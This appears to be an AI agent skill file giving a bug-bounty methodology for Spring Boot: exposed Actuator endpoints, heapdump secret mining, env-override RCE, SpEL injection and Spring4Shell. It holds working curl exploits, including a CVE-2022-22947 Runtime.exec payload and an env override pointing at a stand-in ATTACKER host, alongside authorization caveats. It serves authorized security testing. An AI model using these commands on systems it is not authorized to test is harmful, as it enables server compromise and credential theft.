---
name: hunt-springboot
description: 'Hunts Spring Boot / Spring framework misconfigurations and RCE on Java
  web apps — exposed Actuator endpoints (/actuator, /actuator/env, /actuator/heapdump,
  /actuator/mappings, /actuator/configprops, /actuator/loggers, /actuator/threaddump,
  /actuator/gateway/routes, /actuator/jolokia), environment-property override → RCE
  (env POST + refresh, or eureka/xstream/logging.config gadgets), heapdump secret
  mining (extract credentials/tokens from JVM memory), Spring Expression Language
  (SpEL) injection, Spring Cloud Gateway SpEL RCE (CVE-2022-22947), Spring4Shell data-
  binding RCE (CVE-2022-22965), H2 console CREATE ALIAS RCE, Jolokia/JMX MBean abuse,
  and Eureka/registry exposure. Use when the target is Spring Boot (Whitelabel error
  page, X-Application-Context, /actuator present), hunting exposed actuators, mining a
  heapdump for secrets, or escalating env-override to RCE. Activates for /actuator
  probes, heapdump downloads, #{} SpEL payloads, /h2-console, and Jolokia endpoints.

  '
domain: cybersecurity
subdomain: web-application-security
tags:
- spring-boot
- actuator
- heapdump
- SpEL-injection
- env-override-RCE
- spring4shell
- jolokia
- h2-console
- secret-mining
- bug-bounty
- ATT&CK-T1190
- OWASP-A05
- OWASP-A06
version: 1.0.0
author: 'uphiago (recon-skills, MIT) — re-authored for Hannibal'
license: MIT
mitre_attack:
- T1190
owasp:
- A05:2021-Security-Misconfiguration
- A06:2021-Vulnerable-and-Outdated-Components
related_skills:
- hunt-rce
- hunt-deserialization
- hunt-ssrf
- source-leak-hunt
- hunt-jwt
---
# Hunt: Spring Boot Misconfiguration & RCE

## When to Use

Use this skill when the target is a Spring Boot / Spring application — identified by a Whitelabel
error page, an `X-Application-Context` header, `/actuator` responding, or Java/Tomcat stack
signals. The crown jewels are **exposed Actuator management endpoints**: `/actuator/heapdump`
spills live JVM memory (credentials, tokens, session data), `/actuator/env` reveals Spring
properties and secrets, and a writable `/actuator/env` plus `/actuator/refresh` escalates a
config override into remote code execution.

Value is highest where Actuator is reachable unauthenticated, where the app runs an outdated
Spring Framework (Spring4Shell, Spring Cloud Gateway SpEL), or where an H2 console / Jolokia
endpoint is exposed. Priority targets:

- Internet-facing Spring Boot with `/actuator/*` open (esp. `heapdump`, `env`, `gateway/routes`)
- Spring Cloud Gateway instances (`/actuator/gateway/routes` → SpEL RCE, CVE-2022-22947)
- Apps on Spring Framework < 5.3.18 / 5.2.20 on Tomcat + JDK 9+ (Spring4Shell)
- Exposed `/h2-console` and `/actuator/jolokia` (MBean operations)

**Authorization:** only test in-scope Spring targets under a written engagement. Heapdumps
contain real secrets and PII — download only to prove exposure, store securely, and don't
exfiltrate beyond what evidences the finding. Env-override → RCE, H2 `CREATE ALIAS`, and SpEL
command execution change server state and run code — confirm RCE is in scope, prefer a benign
proof (OOB callback / `id`), and never run destructive commands.

## Prerequisites

- `curl` + `jq` for endpoint enumeration and JSON parsing.
- An OOB listener (Collaborator / interactsh) to prove blind RCE/SSRF callbacks.
- For heapdump mining: the file plus `strings`/`grep` (or a heap analyzer like Eclipse MAT).
- Knowledge of the Spring Boot major version — Actuator paths differ: Boot 1.x uses bare paths
  (`/env`, `/heapdump`); Boot 2.x/3.x prefixes them under `/actuator/`.

## The Secret/RCE Proof Gate (read first — non-negotiable)

**A 200 on `/actuator` is not a finding. The claim requires a retrieved secret or a confirmed
code-execution / OOB callback — not mere endpoint reachability.**

**NOT confirmation:**
- `/actuator` returns a links index (`_links`) — that's discovery, not impact; enumerate further.
- A Whitelabel error page with a 200 — Spring returns 200 on many error views; not exposure.
- `#{7*7}` reflected literally (`7*7`) — no SpEL evaluation occurred.

**IS confirmation:**
- A credential/token/connection-string extracted from `/actuator/env` or a `heapdump`, shown to
  be live or clearly sensitive.
- `#{7*7}` returning `49` (SpEL evaluated), or a command payload producing an OOB callback / `id`
  output.
- An env override followed by behavior change proving code execution (e.g. a logging/`xstream`
  gadget firing an OOB request).

**Workflow:** enumerate `/actuator` → pull `env`/`configprops`/`heapdump` → extract and **verify**
a real secret, or land a benign RCE/SSRF callback → only then claim. Reachability alone is, at
most, informational.

## Workflow

### Step 1 — Fingerprint and locate Actuator
```bash
curl -s https://target.com/actuator | jq .          # Boot 2.x/3.x index
curl -s https://target.com/actuator/health          # quick liveness
# Boot 1.x bare paths:
for p in env health metrics dump trace mappings; do
  curl -s -o /dev/null -w "%{http_code} $p\n" "https://target.com/$p"; done
```
Look for `Whitelabel Error Page`, `X-Application-Context`, or a JSON `_links` map.

### Step 2 — Enumerate sensitive actuators
```bash
for e in env configprops mappings beans heapdump threaddump loggers httptrace \
         metrics gateway/routes jolokia scheduledtasks; do
  curl -s -o /dev/null -w "%{http_code}  /actuator/$e\n" "https://target.com/actuator/$e"; done
```
Flag `200`s on `env`, `configprops`, `heapdump`, `gateway/routes`, `jolokia` as high priority.

### Step 3 — Mine /actuator/env and /configprops for secrets
```bash
curl -s https://target.com/actuator/env | jq '.. | .value? // empty' | \
  grep -iE 'password|secret|token|key|jdbc|aws|api'
```
Note: Boot masks some values as `******`, but `configprops`, property names, and partial values
often still leak — and a `heapdump` recovers the unmasked originals.

### Step 4 — Heapdump secret mining
```bash
curl -s https://target.com/actuator/heapdump -o heap.hprof
strings heap.hprof | grep -iE 'password=|secret|bearer |jdbc:|AKIA|api[_-]?key' | sort -u | head
```
A `.hprof` is a full memory snapshot — DB credentials, JWT signing keys, session tokens, and
in-flight request data are routinely recoverable. Verify a recovered credential is live (Gate).

### Step 5 — Env-override → RCE
When `/actuator/env` accepts POST and `/actuator/refresh` exists, override a property that the
app dereferences into a network/class load, then refresh to trigger it. Classic vectors:
```bash
# 1) Point a logging/config or eureka/xstream property at an attacker-hosted gadget
curl -s -X POST https://target.com/actuator/env -H 'Content-Type: application/json' \
  -d '{"name":"eureka.client.serviceUrl.defaultZone","value":"http://ATTACKER/x"}'
# 2) Trigger reload
curl -s -X POST https://target.com/actuator/refresh
# Confirm via OOB callback; chain to a deserialization/xstream gadget for code exec.
```
This is the canonical Spring Boot Actuator RCE path — treat the override as a deserialization
delivery channel (see hunt-deserialization) and confirm with a benign OOB hit first.

### Step 6 — Spring Cloud Gateway SpEL RCE (CVE-2022-22947)
If `/actuator/gateway/routes` is exposed, add a route whose filter contains a SpEL payload, then
refresh and hit the route:
```bash
curl -s -X POST https://target.com/actuator/gateway/routes/hannibal -H 'Content-Type: application/json' \
  -d '{"id":"hannibal","filters":[{"name":"AddResponseHeader","args":{"name":"X-R","value":"#{T(java.lang.Runtime).getRuntime().exec(new String[]{\"id\"})}"}}],"uri":"http://example.com"}'
curl -s -X POST https://target.com/actuator/gateway/refresh
curl -s https://target.com/hannibal   # filter evaluates the SpEL
# clean up the injected route afterward
```

### Step 7 — SpEL injection in app inputs
Probe user-controlled fields that feed `SpelExpressionParser`:
```
#{7*7}            → expect 49 if evaluated
#{T(java.lang.Runtime).getRuntime().exec('id')}
```
Escalate only with a benign command + OOB confirmation.

### Step 8 — H2 console & Jolokia
```bash
curl -s -o /dev/null -w "%{http_code}\n" https://target.com/h2-console   # JDBC + CREATE ALIAS → RCE
curl -s https://target.com/actuator/jolokia/list | jq .                  # MBean ops over HTTP
```

## Payload / Endpoint Reference

```
# Actuator (Boot 2/3)   /actuator{,/env,/configprops,/heapdump,/threaddump,/mappings,/beans,
                        /loggers,/httptrace,/metrics,/gateway/routes,/jolokia,/scheduledtasks}
# Actuator (Boot 1)     /env  /heapdump  /dump  /trace  /mappings  /configprops
# Secret mining          env/configprops jq filter · strings heap.hprof | grep -i password/secret/jdbc
# Env-override RCE        POST /actuator/env (eureka/xstream/logging.config) + POST /actuator/refresh
# Gateway SpEL RCE        POST /actuator/gateway/routes + /gateway/refresh   (CVE-2022-22947)
# SpEL probe              #{7*7} → 49 ; #{T(java.lang.Runtime).getRuntime().exec('id')}
# Spring4Shell            class.module.classLoader.* data-binding (CVE-2022-22965, Tomcat+JDK9+)
# H2 / Jolokia            /h2-console (CREATE ALIAS) ; /actuator/jolokia (MBean exec)
```

## Validation Gate (before reporting)

Confirm all three — the grounding gate:

1. **What can the attacker do now?** A retrieved live secret (with where it came from —
   `env`/`heapdump`) or a confirmed code-execution proof (`#{7*7}`→`49`, an `id` output, or an
   OOB callback from an env-override/SpEL chain). Not "`/actuator` returned 200."
2. **What does the victim lose?** Credential/secret confidentiality (DB, signing keys, cloud
   creds), or full server compromise via RCE. Quantify the blast radius of the recovered secret.
3. **Reproducible in 10 minutes from scratch?** The exact `curl` to the endpoint, the extracted
   value (or callback), and a re-run that reproduces it — no reliance on a one-time memory state
   or a since-rotated key.

## Key Concepts

| Term | Definition |
|------|-----------|
| **Actuator** | Spring Boot management endpoints (`/actuator/*`); exposed ones leak config/secrets or enable RCE |
| **heapdump** | A full JVM memory snapshot (`.hprof`) — recovers unmasked credentials/tokens/session data |
| **env-override RCE** | POST a property to `/actuator/env` + `/refresh` to drive a gadget (eureka/xstream/logging) into code exec |
| **SpEL** | Spring Expression Language; user-controlled `#{...}` evaluates server-side → command execution |
| **Spring4Shell** | CVE-2022-22965 data-binding RCE via `class.module.classLoader` on Tomcat + JDK 9+ |
| **Jolokia** | HTTP bridge to JMX MBeans; exposed, it enables MBean operations and lateral movement |

## Tools & Systems

- **curl + jq** — actuator enumeration and `env`/`configprops` secret extraction
- **strings / grep / Eclipse MAT** — mine `heapdump` `.hprof` files for credentials
- **Burp Collaborator / interactsh** — confirm blind RCE/SSRF from env-override and SpEL chains
- **ysoserial / gadget chains** — payload generation when env-override delivers a deserialization sink

## Common Pitfalls

- **Reporting `/actuator` reachability as the bug.** The `_links` index is discovery — pull a
  real secret or land an RCE callback (see the Proof Gate).
- **Trusting masked `env` values.** `******` masking hides values in `env` but `heapdump` and
  `configprops` recover them — keep going.
- **Whitelabel 200 confusion.** Spring serves 200 on many error views; a 200 isn't exposure.
- **Forgetting Boot 1.x bare paths.** No `/actuator/` prefix on Boot 1 — probe `/env`, `/heapdump`
  directly.
- **Destructive RCE on prod.** Use benign proofs (`id`/OOB); never run shutdown or data-altering
  commands, and remove any injected gateway route.

## Related Skills & Chains

- **hunt-rce** — env-override, Gateway SpEL, Spring4Shell, and H2 `CREATE ALIAS` are all RCE
  primitives; this skill is the Spring-specific delivery, hunt-rce the exploitation discipline.
- **hunt-deserialization** — env-override typically drives an xstream/Java gadget; pair the
  property injection here with gadget-chain construction there.
- **hunt-ssrf** — `eureka`/config URL overrides and a blind env-RCE first manifest as an OOB
  HTTP callback; confirm and pivot with the SSRF skill.
- **source-leak-hunt** / **hunt-jwt** — heapdump-recovered JWT signing keys feed token forgery
  (hunt-jwt); leaked source/config aids gadget selection.

---
*Adapted under MIT from the `recon-skills` project (github.com/uphiago/recon-skills),
re-authored into Hannibal's skill format. The upstream source was returned only in summarized
form at authoring time; this skill was written from established, accurate Spring Boot assessment
methodology (Actuator exposure, heapdump mining, env-override RCE, SpEL/Gateway CVE-2022-22947,
Spring4Shell CVE-2022-22965, H2/Jolokia).*
